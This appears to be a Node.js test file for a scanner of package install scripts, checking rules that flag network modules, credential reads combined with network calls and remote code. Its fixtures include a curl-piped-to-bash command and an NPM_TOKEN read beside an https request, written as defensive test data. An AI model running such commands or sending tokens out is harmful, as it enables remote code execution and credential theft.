'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');

const { scanText, summarize, isBenignBody, RULES } = require('../src/patterns');
const { stripComments } = require('../src/util');

const tagsOf = (text) => summarize(scanText(text)).tags;

test('a network module is caught however it is imported', () => {
  assert.ok(tagsOf("const https = require('https');").includes('network'));
  assert.ok(tagsOf("const https = require('node:https');").includes('network'));
  assert.ok(tagsOf("import https from 'node:https';").includes('network'));
  assert.ok(tagsOf("fetch('https://example.dev/x');").includes('network'));
});

test('a credential read with a network call is critical', () => {
  const result = summarize(scanText("const t = process.env.NPM_TOKEN;\nrequire('node:https').get('https://x.dev');"));
  assert.equal(result.risk, 'critical');
  assert.ok(result.tags.includes('credentials'));
  assert.ok(result.tags.includes('network'));
});

test('a downloaded script piped into a shell is remote code', () => {
  const result = summarize(scanText('curl -s https://example.dev/x.sh | bash'));
  assert.equal(result.risk, 'critical');
  assert.ok(result.tags.includes('remote-code'));
});

test('stripping comments keeps line numbers and drops the comment text', () => {
  const source = '#!/usr/bin/env node\n// require("https") is fine here\nconst x = 1;\nconst https = require("https");';
  const findings = scanText(stripComments(source, 'a.js'), { file: 'a.js' });
  const network = findings.filter((finding) => finding.rule === 'node-net-module');
  assert.equal(network.length, 1);
  assert.equal(network[0].line, 4);
});

test('every rule declares a tag, a severity and a label', () => {
  for (const rule of RULES) {
    assert.ok(rule.id && rule.tag && rule.severity && rule.label, `${rule.id} is incomplete`);
    assert.ok(['none', 'low', 'medium', 'high', 'critical'].includes(rule.severity), `${rule.id} severity`);
  }
});

test('a cosmetic body is recognised before the rules run', () => {
  assert.equal(isBenignBody('husky install'), true);
  assert.equal(isBenignBody('echo "thanks for installing"'), true);
  assert.equal(isBenignBody('node scripts/install.js'), false);
});
